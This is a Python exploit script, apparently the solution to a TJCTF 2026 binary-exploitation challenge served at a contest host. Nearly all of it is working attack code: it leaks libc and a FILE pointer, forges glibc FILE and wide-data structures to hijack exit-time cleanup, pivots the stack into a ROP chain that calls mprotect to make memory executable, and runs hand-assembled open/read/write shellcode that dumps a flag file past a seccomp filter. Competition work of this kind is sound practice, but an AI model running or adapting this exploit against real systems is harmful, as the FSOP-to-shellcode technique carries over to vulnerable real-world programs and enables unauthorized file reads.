#!/usr/bin/env python3
"""
TJCTF 2026 - pwn/0x78  (nc tjc.tf 31378)

Final approach: FSOP stack pivot → ROP mprotect → shellcode (open + read + write).

The pwn.red/jail seccomp blocks fork/execve but allows open/read/write/mprotect.
Plain ROP with libc's `write()` wrapper produced no observable output for
unclear reasons (most likely libc internal cancellation/state-check failures
under our corrupted heap). The fix is to make a region RWX with mprotect,
then jump to raw shellcode that uses direct `syscall` instructions —
bypassing all libc wrappers and their state checks.

Chain trigger: at exit cleanup, _IO_cleanup → fp->vtable->__overflow
(= _IO_wfile_overflow) → _IO_wdoallocbuf → `call [wide_vtable + 0x68]`
with rdx = wide_data (preserved from _IO_wfile_overflow's `mov rdx, [rdi+0xa0]`).

Layout (wide_data = fp+0xb0 — pivot rsp lands inside the ROP):
  fp+0xa0  (=fread_p[0])     : wide_data ptr value
  fp+0xb0  (=fread_p[0x10])  : ROP slot 0 (first gadget after pivot)
  fp+0xc8  (=fread_p[0x28])  : 0  (wide_data._IO_write_base — CHAIN GATE)
  fp+0xd8  (=fread_p[0x38])  : _IO_wfile_jumps  (fp's vtable — REQUIRED)
  fp+0xe0  (=fread_p[0x40])  : 0  (wide_data._IO_buf_base — CHAIN GATE)
  fp+0x190 (=fread_p[0xf0])  : fake_jumps_addr (wide_data._wide_vtable)

ROP chain (in fread_p, slot indices map to fp+0xb0 + N*8):
  0  : pop rdi ; ret
  1  : page_addr  (fp & ~0xfff)
  2  : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret  (skips 3,4,5,6)
  3  : 0           CONSTRAINT
  4  : junk
  5  : wfile_jumps CONSTRAINT
  6  : 0           CONSTRAINT
  7  : pop rsi ; ret
  8  : 0x2000     (2 pages)
  9  : pop rdx ; ret
  10 : 7          (PROT_RWX)
  11 : mprotect
  12 : shellcode_addr  (= fp + 0xb0 + 13*8 = fp+0x118, start of shellcode)
  13.. : shellcode bytes

Shellcode (hand-assembled, 61 bytes) executes:
  open(flag_path, O_RDONLY) -> fd
  read(fd, testbuf, 0x100)  -> n bytes
  write(1, testbuf, n)      -> exfiltrate flag

Run:
  python3 solve.py remote
"""
import sys, struct, time, re
from pwn import remote, process, context, PTY

context.arch = "amd64"
REMOTE = ("tjc.tf", 31378)

# libc 2.42 offsets
LIBC_PUTS              = 0x84ed0
LIBC_IO_WFILE_JUMPS    = 0x21a020
LIBC_MPROTECT          = 0x121bb0   # mprotect
LIBC_POP_RDI           = 0x2e6c5
LIBC_POP_RSI           = 0x30081
LIBC_POP_RDX           = 0x120272
LIBC_POP_4             = 0x2e6be    # pop r12; pop r13; pop r14; pop r15; ret
LIBC_MOV_RSP_RDX_RET   = 0x5df80

P = lambda x: struct.pack("<Q", x & ((1 << 64) - 1))
P32 = lambda x: struct.pack("<I", x & 0xffffffff)


def build_shellcode(flag_path_addr, buf_addr):
    """Hand-assembled ORW shellcode (61 bytes)."""
    sc = b""
    # open(flag_path, O_RDONLY)
    sc += b"\x48\xbf" + P(flag_path_addr)        # mov rdi, flag_path
    sc += b"\x48\x31\xf6"                         # xor rsi, rsi
    sc += b"\x48\x31\xd2"                         # xor rdx, rdx
    sc += b"\x6a\x02"                             # push 2
    sc += b"\x58"                                 # pop rax    (SYS_open=2)
    sc += b"\x0f\x05"                             # syscall    -> rax = fd

    # read(fd, buf, 0x100)
    sc += b"\x48\x89\xc7"                         # mov rdi, rax
    sc += b"\x48\xbe" + P(buf_addr)               # mov rsi, buf
    sc += b"\xba\x00\x01\x00\x00"                 # mov edx, 0x100
    sc += b"\x48\x31\xc0"                         # xor rax, rax  (SYS_read=0)
    sc += b"\x0f\x05"                             # syscall    -> rax = n

    # write(1, buf, n)
    sc += b"\x48\x89\xc2"                         # mov rdx, rax
    sc += b"\xbf\x01\x00\x00\x00"                 # mov edi, 1
    # rsi still = buf
    sc += b"\xb8\x01\x00\x00\x00"                 # mov eax, 1  (SYS_write)
    sc += b"\x0f\x05"                             # syscall

    # infinite loop so output gets a chance to flush
    sc += b"\xeb\xfe"                             # jmp $
    return sc


def build(fp_addr, libc_base):
    testbuf_addr     = fp_addr - 0x88
    fake_jumps_addr  = testbuf_addr + 0x68
    wide_data_addr   = fp_addr + 0xb0
    flag_path_addr   = fp_addr + 0x60
    pivot_gadget     = libc_base + LIBC_MOV_RSP_RDX_RET

    # Page-aligned start of fp's page (might need 2 pages of mprotect to cover shellcode)
    page_addr        = fp_addr & ~0xfff

    # Shellcode location — at fread_p[0x78] (= ROP slot 13 onwards)
    shellcode_addr   = fp_addr + 0x118

    sc = build_shellcode(flag_path_addr, testbuf_addr)
    assert len(sc) <= 0x70, f"shellcode too long: {len(sc)} bytes"

    # -------- INITIAL READ (fp[0..0x78]) ----------------------------------
    initial = bytearray(b"\x00" * 0x78)
    initial[0:4]         = b"a&sh"
    initial[0x38:0x40]   = P(fp_addr + 0xa0)
    initial[0x40:0x48]   = P(fp_addr + 0x1a0)
    initial[0x48:0x50]   = P(pivot_gadget)
    initial[0x58:0x60]   = P(fake_jumps_addr)
    initial[0x60:0x60+18] = b"/srv/app/flag.txt\x00"

    # -------- FREAD PAYLOAD ------------------------------------------------
    fread_p = bytearray(b"\x00" * 0x100)
    fread_p[0x00:0x08]   = P(wide_data_addr)
    fread_p[0x38:0x40]   = P(libc_base + LIBC_IO_WFILE_JUMPS)
    fread_p[0xf0:0xf8]   = P(fake_jumps_addr)

    rop_slots = {
        0:  libc_base + LIBC_POP_RDI,
        1:  page_addr,                        # rdi = page-aligned addr
        2:  libc_base + LIBC_POP_4,           # skip slots 3,4,5,6
        3:  0,                                # CONSTRAINT
        4:  0xdeadbeef00000004,
        5:  libc_base + LIBC_IO_WFILE_JUMPS,  # CONSTRAINT (fp's vtable)
        6:  0,                                # CONSTRAINT
        7:  libc_base + LIBC_POP_RSI,
        8:  0x2000,                           # 2 pages = 8KB
        9:  libc_base + LIBC_POP_RDX,
        10: 7,                                # PROT_READ|PROT_WRITE|PROT_EXEC
        11: libc_base + LIBC_MPROTECT,
        12: shellcode_addr,                   # ret jumps here
    }
    for idx, val in rop_slots.items():
        off = 0x10 + idx * 8
        fread_p[off:off+8] = P(val)

    # Shellcode at offset 0x78 in fread_p (= fp+0x118)
    fread_p[0x78:0x78+len(sc)] = sc

    return bytes(initial), bytes(fread_p)


def pwn(io):
    time.sleep(1)
    initial_out = io.recvrepeat(2)
    m = re.search(rb"File Structure: 0x([0-9a-f]+)", initial_out)
    fp_addr = int(m.group(1), 16)
    m = re.search(rb"libc leak as well: 0x([0-9a-f]+)", initial_out)
    puts_runtime = int(m.group(1), 16)
    libc_base = puts_runtime - LIBC_PUTS

    print(f"[+] fp           = {hex(fp_addr)}")
    print(f"[+] libc base    = {hex(libc_base)}")
    print(f"[+] page (RWX)   = {hex(fp_addr & ~0xfff)}")
    print(f"[+] shellcode @  = {hex(fp_addr + 0x118)}")

    initial, fread_p = build(fp_addr, libc_base)
    io.send(initial + fread_p)
    time.sleep(2)

    try:
        data = io.recvall(timeout=8)
    except EOFError:
        data = b""
    print("---")
    print(data.decode(errors="replace"))
    print(f"---\n[bytes received: {len(data)}]")
    return b"tjctf{" in data


if __name__ == "__main__":
    if "remote" in sys.argv:
        io = remote(*REMOTE)
    else:
        io = process(["./ld-linux-x86-64.so.2", "--library-path", ".", "./Ox78"],
                     stdin=PTY, stdout=PTY)
    ok = pwn(io)
    io.close()
    sys.exit(0 if ok else 1)
